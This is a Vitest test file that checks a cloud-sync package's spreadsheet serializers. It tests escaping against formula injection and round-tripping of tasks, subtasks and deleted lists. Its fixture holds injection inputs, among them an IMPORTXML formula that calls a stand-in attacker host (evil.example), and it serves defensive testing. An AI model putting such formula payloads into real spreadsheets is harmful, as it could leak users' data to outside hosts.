import { describe, it, expect } from 'vitest';
import { tasksSerializer, listsSerializer } from '@quodo/cloud-providers';

describe('@quodo/cloud-providers tabular serializers & formula injection protection', () => {
  it('escapes formula injection in task titles/notes and round-trips subtasks cleanly', () => {
    const original = {
      id: 'task-1',
      listId: 'list_work',
      title: '=SUM(1,2) Malicious task',
      notes: '+IMPORTXML("https://evil.example")',
      priority: 'high',
      dueDate: '2026-12-05',
      subtasks: [
        { id: 's1', title: 'Check latency < 5ms', completed: true },
        { id: 's2', title: 'Verify throughput > 2x', completed: false },
      ],
      completed: false,
      createdAt: 1000,
      updatedAt: 2000,
      _deleted: false,
    };

    const row = tasksSerializer.docToRow(original);
    // Formula-leading '=' must be escaped with leading apostrophe in Sheet cell
    expect(String(row.values[2]).startsWith("'=SUM")).toBe(true);

    const restored = tasksSerializer.rowToDoc({
      ...row,
      headers: tasksSerializer.headers,
    });

    expect(restored.title).toBe('=SUM(1,2) Malicious task');
    expect(restored.priority).toBe('high');
    expect(restored.dueDate).toBe('2026-12-05');
    expect(restored.subtasks).toEqual(original.subtasks);
  });

  it('round-trips custom lists and tombstones accurately', () => {
    const listDoc = {
      id: 'list_custom_1',
      name: 'Side Project',
      color: '#ec4899',
      icon: 'rocket',
      sortOrder: 4,
      isDefault: false,
      createdAt: 500,
      updatedAt: 900,
      _deleted: true,
    };

    const row = listsSerializer.docToRow(listDoc);
    const restored = listsSerializer.rowToDoc({ ...row, headers: listsSerializer.headers });
    expect(restored.name).toBe('Side Project');
    expect(restored._deleted).toBe(true);
  });
});
